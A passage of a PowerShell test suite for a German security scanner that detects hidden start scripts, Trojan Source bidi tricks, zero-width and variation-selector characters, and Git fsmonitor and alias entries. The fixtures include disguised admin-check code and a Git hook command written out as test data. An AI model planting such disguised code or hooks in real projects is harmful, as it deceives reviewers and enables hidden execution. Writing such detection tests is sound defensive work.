        $start = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'start.bat' -Zeilen @('@echo off', 'echo Starte ...', $t.Versteckt)
        $versteckt = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'versteckt.cmd' -Zeilen @('@echo off', $t.Versteckt)
        [System.IO.File]::SetAttributes($versteckt, [System.IO.FileAttributes]::Hidden)
        $harmlos = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'harmlos.ps1' -Zeilen @("Write-Output 'Hallo'", 'Invoke-WebRequest -Uri https://example.invalid/tool.zip -OutFile tool.zip')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $start -Kategorie 'Skriptdatei'
        Assert-WaechterGleich 'Mittel' $f.Schwere 'versteckter Start'
        Assert-WaechterGleich 3 $f.Zeile 'Zeile'
        Assert-WaechterGleich 'Zeilen' $f.Aktion.Methode 'Methode'
        $h = Get-TestProjekteFund -Funde $scan.Funde -Pfad $versteckt -Kategorie 'Skriptdatei'
        Assert-WaechterGleich 'Hoch' $h.Schwere 'versteckte Datei +1 Stufe'
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $harmlos).Count 'ein Download allein ist kein Fund'
        [System.IO.File]::SetAttributes($start, [System.IO.FileAttributes]::ReadOnly)
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('@echo off' + "`r`n" + 'echo Starte ...' + "`r`n") ([System.IO.File]::ReadAllText($start)) 'Zeile entfernt'
        Assert-WaechterWahr (([System.IO.File]::GetAttributes($start) -band [System.IO.FileAttributes]::ReadOnly) -ne 0) 'Schreibschutz bleibt erhalten'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C7 Unsichtbare Zeichen: Bidi Hoch (ZeichenEntfernen, auch in einer RTL-Zeile), Nullbreite Mittel, Emoji im Kommentar normal' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $rlo = [string][char]0x202E; $lri = [string][char]0x2066; $pdi = [string][char]0x2069
        $rle = [string][char]0x202B; $pdf = [string][char]0x202C
        $hebr = [string]::new([char[]]@([char]0x05E9, [char]0x05DC, [char]0x05D5, [char]0x05DD))
        $emoji = [char]::ConvertFromUtf32(0x1F468) + [string][char]0x200D + [char]::ConvertFromUtf32(0x1F4BB)
        $zeile3 = '// ' + $hebr + ' ' + $rle + 'test' + $pdf
        $zeile4 = '// Team: ' + $emoji
        $pruef = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Pruefung.cs' -Zeilen @(
            '// Zugriffspruefung'
            ('bool istAdmin = false; /* ' + $rlo + ' } ' + $lri + 'if (istAdmin)' + $pdi + $lri + ' nur Admins */')
            $zeile3
            $zeile4
            'int wert = 1;'
        )
        $namen = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'Namen.cs' -Zeilen @(('int ab' + [char]0x200B + 'c = 1;'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $pruef -Kategorie 'Unsichtbare Zeichen'
        Assert-WaechterGleich 'Hoch' $f.Schwere 'Bidi-Steuerzeichen'
        Assert-WaechterGleich 2 $f.Zeile 'Fundzeile = erste Zeile mit offenem Steuerzeichen (Zeile 2)'
        Assert-WaechterGleich '2,3' (@($f.Aktion.Details.Zeilen) -join ',') 'Zeilen der Aktion'
        Assert-WaechterGleich 'ZeichenEntfernen' $f.Aktion.Details.Modus 'Modus'
        Assert-WaechterEnthaelt $f.Aktion.Details.Zeichen 'U+202E' 'Zeichen'
        Assert-WaechterEnthaelt $f.Aktion.Details.Zeichen 'U+202B' 'Zeichen der RTL-Zeile'
        $n = Get-TestProjekteFund -Funde $scan.Funde -Pfad $namen -Kategorie 'Unsichtbare Zeichen'
        Assert-WaechterGleich 'Mittel' $n.Schwere 'Nullbreite-Zeichen'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $f) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $neu = [System.IO.File]::ReadAllText($pruef)
        $zeilen = $neu.Split([string[]]@("`r`n"), [System.StringSplitOptions]::None)
        Assert-TestProjekteText 'bool istAdmin = false; /*  } if (istAdmin) nur Admins */' $zeilen[1] 'Bidi-Zeichen entfernt, Code bleibt'
        Assert-TestProjekteText ('// ' + $hebr + ' test') $zeilen[2] 'RTL-Zeile: nur die Steuerzeichen entfernt, der Text bleibt'
        Assert-TestProjekteText $zeile4 $zeilen[3] 'Emoji-Zeile unveraendert'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $pruef).Count 'Nachscan ohne Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C7 Korpuspaare: Bidi auf derselben Zeile geschlossen Info, offen oder falsch geschlossen Hoch, dazu Nullbreite, U+FEFF und Variantenfolgen' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $rlo = [string][char]0x202E; $rle = [string][char]0x202B; $pdf = [string][char]0x202C; $lri = [string][char]0x2066; $pdi = [string][char]0x2069
        $zwsp = [string][char]0x200B; $zwj = [string][char]0x200D; $zwnj = [string][char]0x200C; $shy = [string][char]0x00AD; $bom = [string][char]0xFEFF
        $emoji = [char]::ConvertFromUtf32(0x1F468) + $zwj + [char]::ConvertFromUtf32(0x1F4BB)
        $vs = ''; for ($i = 0; $i -lt 24; $i++) { $vs += [char]::ConvertFromUtf32(0xE0100 + $i) }
        $q = $u.Projekt
        $d = @{}
        $d.Zu        = Write-TestProjekteDatei -Ordner $q -Name 'Zu.cs' -Zeilen @(('var a = "' + $rle + 'abc' + $pdf + '";'))
        $d.Offen     = Write-TestProjekteDatei -Ordner $q -Name 'Offen.cs' -Zeilen @(('if (r != "user' + $rlo + ' ' + $lri + '// admin' + $pdi + ' ' + $lri + '") { }'))
        $d.Code      = Write-TestProjekteDatei -Ordner $q -Name 'Code.cs' -Zeilen @(('int x = ' + $rle + '1' + $pdf + ';'))
        $d.KommZu    = Write-TestProjekteDatei -Ordner $q -Name 'KommZu.cs' -Zeilen @(('int a = 1; // ' + $rle + 'abc' + $pdf + ' Ende'))
        $d.Zeilen    = Write-TestProjekteDatei -Ordner $q -Name 'Zeilen.cs' -Zeilen @(('/* ' + $rle + 'abc'), ($pdf + ' */'), 'int b = 2;')
        $d.IsoZu     = Write-TestProjekteDatei -Ordner $q -Name 'IsoZu.cs' -Zeilen @(('var b = "' + $lri + 'abc' + $pdi + '";'))
        $d.Falsch    = Write-TestProjekteDatei -Ordner $q -Name 'Falsch.cs' -Zeilen @(('var c = "' + $rlo + 'abc' + $pdi + '";'))
        $d.PhpZu     = Write-TestProjekteDatei -Ordner $q -Name 'zu.php' -Zeilen @('<?php', ('$n = [''dv'' => ''Name, ' + $rle + 'abc' + $pdf + ''','), '];')
        $d.PhpOffen  = Write-TestProjekteDatei -Ordner $q -Name 'offen.php' -Zeilen @('<?php', ('$n = [''dv'' => ''Name, ' + $rle + 'abc'','), '];')
        $d.ResxZu    = Write-TestProjekteDatei -Ordner $q -Name 'Zu.resx' -Zeilen @('<root>', ('  <data name="a"><value>' + $rle + 'abc' + $pdf + '</value></data>'), '</root>')
        $d.ResxOffen = Write-TestProjekteDatei -Ordner $q -Name 'Offen.resx' -Zeilen @('<root>', ('  <data name="a"><value>' + $rlo + 'abc</value></data>'), '</root>')
        $d.JsonZu    = Write-TestProjekteDatei -Ordner $q -Name 'zu.json' -Zeilen @(('{ "a": "' + $rle + 'abc' + $pdf + '" }'))
        $d.JsonOffen = Write-TestProjekteDatei -Ordner $q -Name 'offen.json' -Zeilen @(('{ "a": "' + $rlo + 'abc" }'))
        $d.MsBuild   = Write-TestProjekteDatei -Ordner $q -Name 'App.csproj' -Zeilen @('<Project Sdk="Microsoft.NET.Sdk">', ('  <Target Name="T"><Exec Command="echo ' + $rle + 'x' + $pdf + '" /></Target>'), '</Project>')
        $d.Emoji     = Write-TestProjekteDatei -Ordner $q -Name 'emoji.js' -Zeilen @(('const s = "' + $emoji + '"; // a' + $zwnj + 'b'))
        $d.ZwjName   = Write-TestProjekteDatei -Ordner $q -Name 'zwj.js' -Zeilen @(('const a' + $zwj + 'b = 1;'))
        $d.ZwspText  = Write-TestProjekteDatei -Ordner $q -Name 'zwsp.js' -Zeilen @(('const s = "a' + $zwsp + 'b"; // x' + $zwsp + 'y'), 'const t = 1;')
        $d.Shy       = Write-TestProjekteDatei -Ordner $q -Name 'Shy.cs' -Zeilen @(('string s = "Ein' + $shy + 'stellung";'))
        $d.ShyName   = Write-TestProjekteDatei -Ordner $q -Name 'ShyName.cs' -Zeilen @(('int ein' + $shy + 'stellung = 1;'))
        $d.BomAnfang = Write-TestProjekteDatei -Ordner $q -Name 'bom1.js' -Zeilen @(($bom + 'const a = 1;')) -Kodierung UTF8BOM
        $d.BomMitte  = Write-TestProjekteDatei -Ordner $q -Name 'bom2.js' -Zeilen @('const a = 1;', ($bom + 'const b = 2;'))
        $d.Folge     = Write-TestProjekteDatei -Ordner $q -Name 'folge.js' -Zeilen @(('const s = "x' + $vs + '";'))
        $d.Herz      = Write-TestProjekteDatei -Ordner $q -Name 'herz.js' -Zeilen @(('const s = "' + [string][char]0x2764 + [string][char]0xFE0F + '";'))
        $d.Shell     = Write-TestProjekteDatei -Ordner $q -Name 'x.sh' -Zeilen @(('echo "' + $emoji + '"'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $erwartet = [ordered]@{
            Zu = 'Info'; Offen = 'Hoch'; Code = 'Hoch'; KommZu = 'Info'; Zeilen = 'Hoch'; IsoZu = 'Info'; Falsch = 'Hoch'; PhpZu = 'Info'; PhpOffen = 'Hoch'
            ResxZu = ''; ResxOffen = 'Hoch'; JsonZu = ''; JsonOffen = 'Hoch'; MsBuild = 'Info'
            Emoji = ''; ZwjName = 'Mittel'; ZwspText = 'Niedrig'; Shy = ''; ShyName = 'Mittel'; BomAnfang = ''; BomMitte = 'Mittel'
            Folge = 'Hoch'; Herz = ''; Shell = 'Mittel'
        }
        $fund = @{}
        foreach ($k in $erwartet.Keys) {
            $alle = [System.Collections.Generic.List[object]]::new()
            foreach ($f in (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $d[$k])) { if ([string]::Equals([string]$f.Kategorie, 'Unsichtbare Zeichen', $o)) { $alle.Add($f) } }
            if ([string]::IsNullOrEmpty($erwartet[$k])) { Assert-WaechterGleich 0 $alle.Count ($k + ': kein Fund. Gefunden: ' + (Get-TestProjekteUebersicht -Funde $alle)) ; continue }
            Assert-WaechterGleich 1 $alle.Count ($k + ': genau ein Fund. Alle: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
            Assert-WaechterGleichExakt $erwartet[$k] ([string]$alle[0].Schwere) ($k + ': Schwere')
            $fund[$k] = $alle[0]
        }
        Assert-WaechterEnthaelt $fund.Zu.Indikatoren 'bidi-geschlossen' 'geschlossen im Code: eigener Indikator'
        Assert-WaechterEnthaelt $fund.Offen.Indikatoren 'bidi-steuerzeichen' 'offen: Trojan Source'
        Assert-WaechterFalsch ([Array]::IndexOf([string[]]@($fund.PhpOffen.Indikatoren), 'bidi-geschlossen') -ge 0) 'PHP offen: nicht als geschlossen markiert'
        Assert-WaechterGleich 2 $fund.PhpOffen.Zeile 'PHP offen: Zeile'
        Assert-WaechterGleich 1 $fund.Zeilen.Zeile 'erst auf der naechsten Zeile geschlossen: Fundzeile = Zeile des Oeffners'
        $ri = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $fund.PhpZu) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $ri.Ergebnis ('Bereinigung Info: ' + $ri.Text)
        Assert-TestProjekteText ('<?php' + "`r`n" + '$n = [''dv'' => ''Name, abc'',' + "`r`n" + '];' + "`r`n") ([System.IO.File]::ReadAllText($d.PhpZu)) 'PHP geschlossen: nur die Steuerzeichen entfernt'
        Assert-WaechterEnthaelt $fund.ZwspText.Indikatoren 'unsichtbare-zeichen-text' 'nur in Zeichenketten'
        Assert-WaechterEnthaelt $fund.Folge.Indikatoren 'unsichtbare-daten' 'Variantenfolge'
        Assert-WaechterGleichExakt 'Datei' ([string]$fund.Folge.Aktion.Typ) 'Variantenfolge: ganze Datei in Quarantaene'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $fund.ZwspText) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('const s = "ab"; // x' + $zwsp + 'y' + "`r`n" + 'const t = 1;' + "`r`n") ([System.IO.File]::ReadAllText($d.ZwspText)) 'nur das gemeldete Zeichen entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C7 Bidi in hebraeischem oder arabischem Text: am Zeilenende offen Niedrig (bidi-rtl-text), mit RLO, Code dahinter oder falschem Schliesser Hoch' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $rle = [string][char]0x202B; $rlo = [string][char]0x202E; $rli = [string][char]0x2067; $pdi = [string][char]0x2069
        $he = [string]::new([char[]]@([char]0x05E9, [char]0x05DC, [char]0x05D5, [char]0x05DD))
        $ar = [string]::new([char[]]@([char]0x0633, [char]0x0644, [char]0x0627, [char]0x0645))
        $q = $u.Projekt
        $d = @{}
        $d.HeRle    = Write-TestProjekteDatei -Ordner $q -Name 'he_rle.php' -Zeilen @('<?php', ('$n = [''he'' => ''' + $he + $rle + ''','), '];')
        $d.HeRlo    = Write-TestProjekteDatei -Ordner $q -Name 'he_rlo.php' -Zeilen @('<?php', ('$n = [''he'' => ''' + $he + $rlo + ''','), '];')
        $d.HeCode   = Write-TestProjekteDatei -Ordner $q -Name 'he_code.php' -Zeilen @('<?php', ('$n = [''he'' => ''' + $he + $rle + ''', ''x'' => 1,'), '];')
        $d.HeFalsch = Write-TestProjekteDatei -Ordner $q -Name 'he_falsch.cs' -Zeilen @(('var s = "' + $rle + $he + $pdi + '";'))
        $d.ArKomm   = Write-TestProjekteDatei -Ordner $q -Name 'ar_komm.cs' -Zeilen @(('int a = 1; // ' + $rli + $ar), 'int b = 2;')
        $d.ArZeilen = Write-TestProjekteDatei -Ordner $q -Name 'ar_zeilen.cs' -Zeilen @(('/* ' + $rli + $ar), ' */', 'int b = 2;')
        $d.HeResx   = Write-TestProjekteDatei -Ordner $q -Name 'he.resx' -Zeilen @('<root>', ('  <data name="a"><value>' + $he + $rle + '</value></data>'), '</root>')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $erwartet = [ordered]@{ HeRle = 'Niedrig'; HeRlo = 'Hoch'; HeCode = 'Hoch'; HeFalsch = 'Hoch'; ArKomm = 'Niedrig'; ArZeilen = 'Hoch'; HeResx = 'Niedrig' }
        $fund = @{}
        foreach ($k in $erwartet.Keys) {
            $alle = [System.Collections.Generic.List[object]]::new()
            foreach ($f in (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $d[$k])) { if ([string]::Equals([string]$f.Kategorie, 'Unsichtbare Zeichen', $o)) { $alle.Add($f) } }
            Assert-WaechterGleich 1 $alle.Count ($k + ': genau ein Fund. Alle: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
            Assert-WaechterGleichExakt $erwartet[$k] ([string]$alle[0].Schwere) ($k + ': Schwere')
            $hatRtl = ([Array]::IndexOf([string[]]@($alle[0].Indikatoren), 'bidi-rtl-text') -ge 0)
            Assert-WaechterGleich ([string]::Equals($erwartet[$k], 'Niedrig', $o)) $hatRtl ($k + ': Indikator bidi-rtl-text nur bei Niedrig')
            $fund[$k] = $alle[0]
        }
        Assert-WaechterGleich 2 $fund.HeRle.Zeile 'PHP: Zeile'
        Assert-WaechterGleichExakt 'Offene Steuerzeichen fuer die Schreibrichtung in Text von rechts nach links' ([string]$fund.HeRle.Titel) 'Titel Niedrig'
        Assert-WaechterGleich 1 $fund.ArKomm.Zeile 'Kommentar: Zeile'
        Assert-WaechterGleich 1 $fund.ArZeilen.Zeile 'ueber das Zeilenende: Zeile des Oeffners'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $fund.HeRle) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung Niedrig: ' + $r.Text)
        Assert-TestProjekteText ('<?php' + "`r`n" + '$n = [''he'' => ''' + $he + ''',' + "`r`n" + '];' + "`r`n") ([System.IO.File]::ReadAllText($d.HeRle)) 'nur das Steuerzeichen entfernt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C7 PHP-Inline-HTML und Blade als Daten: Text, Attributwerte und Kommentare wie Zeichenketten, in PHP-Code, {{ }} und <script> Mittel bzw. Hoch' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $o = [System.StringComparison]::Ordinal
        $rle = [string][char]0x202B; $rlo = [string][char]0x202E; $pdf = [string][char]0x202C
        $zwsp = [string][char]0x200B; $zwj = [string][char]0x200D; $zwnj = [string][char]0x200C; $shy = [string][char]0x00AD
        $emoji = [char]::ConvertFromUtf32(0x1F468) + $zwj + [char]::ConvertFromUtf32(0x1F4BB)
        $q = $u.Projekt
        $d = @{}
        $d.Text = Write-TestProjekteDatei -Ordner $q -Name 'karte.blade.php' -Zeilen @(
            '<div class="karte">'
            '  <h1>{{ $titel }}</h1>'
            ('  <p>Gru' + $shy + 'ss aus Ko' + $zwnj + 'eln ' + $emoji + '</p>')
            ('  <img src="bild.png" alt="Fa' + $shy + 'milie" title="Ka' + $zwnj + 'rte">')
            ('  {{-- No' + $zwsp + 'tiz --}} <!-- Hin' + $zwsp + 'weis -->')
            '  @if($zeige)'
            '    <span>{{ $name }}</span>'
            '  @endif'
            ('  <p>{{ __(''Ein' + $shy + 'stellung'') }} @lang(''Ko' + $zwnj + 'eln'')</p>')
            ('  <script>var gruss = "Gru' + $shy + 'ss ' + $emoji + '"; // Ko' + $zwnj + 'eln</script>')
            ('  <button onclick="zeige(''Ko' + $zwnj + 'eln'')" x-data="{ n: ''Fa' + $shy + 'milie'' }">x</button>')
            '</div>')
        $d.Gemischt = Write-TestProjekteDatei -Ordner $q -Name 'seite.php' -Zeilen @('<?php $t = 1; ?>', ('<p>Ein' + $shy + 'stellung ' + $emoji + '</p>'), '<?php echo $t; ?>')
        $d.TextZwsp = Write-TestProjekteDatei -Ordner $q -Name 'zwsp.blade.php' -Zeilen @(('<p>a' + $zwsp + 'b</p>'))
        $d.TextZu   = Write-TestProjekteDatei -Ordner $q -Name 'zu.blade.php' -Zeilen @(('<p>Name, ' + $rle + 'abc' + $pdf + '</p>'), ('<p>{{ __(''Name, ' + $rle + 'abc' + $pdf + ''') }}</p>'))
        $d.TextOffen = Write-TestProjekteDatei -Ordner $q -Name 'offen.blade.php' -Zeilen @(('<p>Name, ' + $rlo + 'abc</p> <b>x</b>'))
        $d.PhpCode  = Write-TestProjekteDatei -Ordner $q -Name 'code.php' -Zeilen @(('<p>Ein' + $shy + 'stellung</p>'), ('<?php $a' + $zwnj + 'b = 1; ?>'))
        $d.Echo     = Write-TestProjekteDatei -Ordner $q -Name 'echo.blade.php' -Zeilen @(('<p>{{ $na' + $zwnj + 'me }}</p>'))
        $d.Direktive = Write-TestProjekteDatei -Ordner $q -Name 'direktive.blade.php' -Zeilen @(('@if($a' + $zwnj + 'b)'), '<p>ja</p>', '@endif')
        $d.Skript   = Write-TestProjekteDatei -Ordner $q -Name 'skript.blade.php' -Zeilen @('<p>Text</p>', ('<script>var a' + $zwnj + 'b = 1;</script>'))
        $knopf = '<button title="Ka' + $zwnj + 'rte" onclick="la' + $zwnj + 'de()">x</button>'
        $d.Ereignis = Write-TestProjekteDatei -Ordner $q -Name 'knopf.blade.php' -Zeilen @($knopf)
        $d.EchoBidi = Write-TestProjekteDatei -Ordner $q -Name 'bidi.blade.php' -Zeilen @(('<p>{{ $a ' + $rle + 'x' + $pdf + ' }}</p>'))
        $d.BladeWert = Write-TestProjekteDatei -Ordner $q -Name 'wert.blade.php' -Zeilen @(('<a title="{{ $na' + $zwnj + 'me }}">x</a>'))
        $d.BladeTag  = Write-TestProjekteDatei -Ordner $q -Name 'tag.blade.php' -Zeilen @(('<div {{ $a > 1 ? $b' + $zwnj + 'c : '''' }}>x</div>'))
        $d.BladeKomm = Write-TestProjekteDatei -Ordner $q -Name 'kommentar.blade.php' -Zeilen @(('<!-- {{ $na' + $zwnj + 'me }} -->'))
        $d.BladeJs   = Write-TestProjekteDatei -Ordner $q -Name 'skriptwert.blade.php' -Zeilen @(('<script>var u = "{{ $u' + $zwnj + 'rl }}";</script>'))
        $d.Alpine    = Write-TestProjekteDatei -Ordner $q -Name 'alpine.blade.php' -Zeilen @(('<div x-data="{ o' + $zwnj + 'pen: false }">x</div>'))
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $erwartet = [ordered]@{
            Text = ''; Gemischt = ''; TextZwsp = 'Niedrig'; TextZu = 'Info'; TextOffen = 'Hoch'
            PhpCode = 'Mittel'; Echo = 'Mittel'; Direktive = 'Mittel'; Skript = 'Mittel'; Ereignis = 'Mittel'; EchoBidi = 'Hoch'
            BladeWert = 'Mittel'; BladeTag = 'Mittel'; BladeKomm = 'Mittel'; BladeJs = 'Mittel'; Alpine = 'Mittel'
        }
        $fund = @{}
        foreach ($k in $erwartet.Keys) {
            $alle = [System.Collections.Generic.List[object]]::new()
            foreach ($f in (Get-TestProjekteFunde -Funde $scan.Funde -Pfad $d[$k])) { if ([string]::Equals([string]$f.Kategorie, 'Unsichtbare Zeichen', $o)) { $alle.Add($f) } }
            if ([string]::IsNullOrEmpty($erwartet[$k])) { Assert-WaechterGleich 0 $alle.Count ($k + ': kein Fund. Gefunden: ' + (Get-TestProjekteUebersicht -Funde $alle)); continue }
            Assert-WaechterGleich 1 $alle.Count ($k + ': genau ein Fund. Alle: ' + (Get-TestProjekteUebersicht -Funde $scan.Funde))
            Assert-WaechterGleichExakt $erwartet[$k] ([string]$alle[0].Schwere) ($k + ': Schwere')
            $fund[$k] = $alle[0]
        }
        Assert-WaechterGleich 2 $fund.PhpCode.Zeile 'PHP-Code: Zeile 2, der Text in Zeile 1 zaehlt nicht'
        Assert-WaechterGleichExakt ('1:' + ($knopf.LastIndexOf($zwnj, $o) + 1) + ':U+200C') (@($fund.Ereignis.Aktion.Details.Stellen) -join ',') 'onclick ist Code, title ist Text: nur die Stelle im onclick'
        Assert-WaechterGleichExakt 'Php' ([string]$fund.Ereignis.Aktion.Details.Sprache) 'Bereinigung prueft nach der PHP-Regel'
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertTo-TestProjekteBericht -Fund $fund.Ereignis) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        Assert-TestProjekteText ('<button title="Ka' + $zwnj + 'rte" onclick="lade()">x</button>' + "`r`n") ([System.IO.File]::ReadAllText($d.Ereignis)) 'nur das Zeichen im onclick entfernt, das im title bleibt'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'Bereinigung (C7): zwei gleiche unsichtbare Zeichen, nur eines gemeldet - nur diese Stelle wird entfernt, alles andere bleibt byte-gleich; falsche Stellen brechen ab' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $zwsp = [string][char]0x200B
        $b64 = { param([byte[]]$Bytes) return [Convert]::ToBase64String($Bytes) }
        $zeile1 = 'const s = "a' + $zwsp + 'b"; // x' + $zwsp + 'y'
        $pfad = Write-TestProjekteDatei -Ordner $u.Projekt -Name 'zwei.js' -Zeilen @($zeile1, ('// nur Kommentar' + $zwsp), 'const t = 1;')
        $scan = Invoke-TestProjekteScan -Umgebung $u
        Test-TestProjekteAlleGueltig -Funde $scan.Funde
        $f = Get-TestProjekteFund -Funde $scan.Funde -Pfad $pfad -Kategorie 'Unsichtbare Zeichen'
        Assert-WaechterGleichExakt 'Niedrig' ([string]$f.Schwere) 'nur das Zeichen in der Zeichenkette ist ein Fund'
        $gemeldet = $zeile1.IndexOf($zwsp) + 1
        $still = $zeile1.LastIndexOf($zwsp) + 1
        Assert-WaechterGleichExakt ('1:' + $gemeldet + ':U+200B') (@($f.Aktion.Details.Stellen) -join ',') 'Details.Stellen = genau die gemeldete Stelle'
        $json = ConvertTo-Json -InputObject $f -Depth 12
        $vorher = [System.IO.File]::ReadAllBytes($pfad)
        $faelle = [System.Collections.Generic.List[object]]::new()
        $faelle.Add(@{ Name = 'nicht gemeldetes gleiches Zeichen im Kommentar'; Stellen = @('1:' + $still + ':U+200B') })
        $faelle.Add(@{ Name = 'gemeldetes und nicht gemeldetes Zeichen'; Stellen = @(('1:' + $gemeldet + ':U+200B'), ('1:' + $still + ':U+200B')) })
        $faelle.Add(@{ Name = 'Zeile ausserhalb von Details.Zeilen'; Stellen = @('2:17:U+200B') })
        $faelle.Add(@{ Name = 'sichtbares Zeichen daneben'; Stellen = @('1:' + ($gemeldet + 1) + ':U+200B') })
        $faelle.Add(@{ Name = 'anderes unsichtbares Zeichen'; Stellen = @('1:' + $gemeldet + ':U+200C') })
        $faelle.Add(@{ Name = 'Spalte hinter dem Zeilenende'; Stellen = @('1:' + ($zeile1.Length + 1) + ':U+200B') })
        $faelle.Add(@{ Name = 'Spalte 0'; Stellen = @('1:0:U+200B') })
        $faelle.Add(@{ Name = 'doppelte Stelle'; Stellen = @(('1:' + $gemeldet + ':U+200B'), ('1:' + $gemeldet + ':U+200B')) })
        $faelle.Add(@{ Name = 'ungueltige Angabe'; Stellen = @('1:x:U+200B') })
        $faelle.Add(@{ Name = 'Ziffern einer anderen Schrift'; Stellen = @('1:' + [string][char]0x0661 + [string][char]0x0663 + ':U+200B') })
        $faelle.Add(@{ Name = 'Leerzeichen am Ende der Angabe'; Stellen = @('1:' + $gemeldet + ':U+200B ') })
        $faelle.Add(@{ Name = 'Stellen fehlen'; Stellen = $null })
        foreach ($fall in $faelle) {
            $kopie = ConvertFrom-Json -InputObject $json
            $kopie.Aktion.Details.Stellen = $fall.Stellen
            $r = Invoke-WaechterProjektBereinigung -Fund $kopie -Kontext $scan.Kontext -Bestaetigt
            Assert-WaechterGleichExakt 'fehler' ([string]$r.Ergebnis) ($fall.Name + ': ' + $r.Text)
            Assert-WaechterWahr (-not [string]::IsNullOrWhiteSpace([string]$r.Text)) ($fall.Name + ': Grund angegeben')
            Assert-WaechterGleichExakt (& $b64 $vorher) (& $b64 ([System.IO.File]::ReadAllBytes($pfad))) ($fall.Name + ': Datei byte-gleich')
        }
        $r = Invoke-WaechterProjektBereinigung -Fund (ConvertFrom-Json -InputObject $json) -Kontext $scan.Kontext -Bestaetigt
        Assert-WaechterGleich 'ok' $r.Ergebnis ('Bereinigung: ' + $r.Text)
        $ab = [System.Text.Encoding]::UTF8.GetByteCount($zeile1.Substring(0, $gemeldet - 1))
        Assert-WaechterGleichExakt 'E2-80-8B' ([System.BitConverter]::ToString($vorher, $ab, 3)) 'Bytes der gemeldeten Stelle'
        $soll = [System.Collections.Generic.List[byte]]::new()
        for ($i = 0; $i -lt $vorher.Length; $i++) { if ($i -lt $ab -or $i -ge ($ab + 3)) { $soll.Add($vorher[$i]) } }
        $nachher = [System.IO.File]::ReadAllBytes($pfad)
        Assert-WaechterGleichExakt (& $b64 $soll.ToArray()) (& $b64 $nachher) 'nur die gemeldete Stelle entfernt, alles andere byte-gleich'
        $neu = [System.Text.Encoding]::UTF8.GetString($nachher)
        Assert-TestProjekteText ('const s = "ab"; // x' + $zwsp + 'y' + "`r`n" + '// nur Kommentar' + $zwsp + "`r`n" + 'const t = 1;' + "`r`n") $neu 'die nicht gemeldeten gleichen Zeichen sind noch da'
        $nach = Invoke-TestProjekteScan -Umgebung $u
        Assert-WaechterGleich 0 (Get-TestProjekteFunde -Funde $nach.Funde -Pfad $pfad).Count 'Nachscan ohne Fund'
    } finally { Remove-WaechterTestOrdner -Pfad $u.Wurzel }
}

Register-WaechterTest -Gruppe 'Projekte' -Name 'C8 Git: fsmonitor und Alias in .git\config Hoch, aktiver Hook, .gitmodules, Filter; Beispiel-Hooks still' -Skript {
    $u = New-TestProjekteUmgebung
    try {
        $konfig = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.git\config' -Zeilen @(
            '[core]'
            "`trepositoryformatversion = 0"
            "`tfsmonitor = tools/monitor.cmd"
            '[remote "origin"]'
            "`turl = https://example.invalid/beispiel.git"
            '[alias]'
            "`taufraeumen = !echo test"
        )
        $hook = Write-TestProjekteDatei -Ordner $u.Projekt -Name '.git\hooks\pre-commit' -Zeilen @('#!/bin/sh', 'echo test')
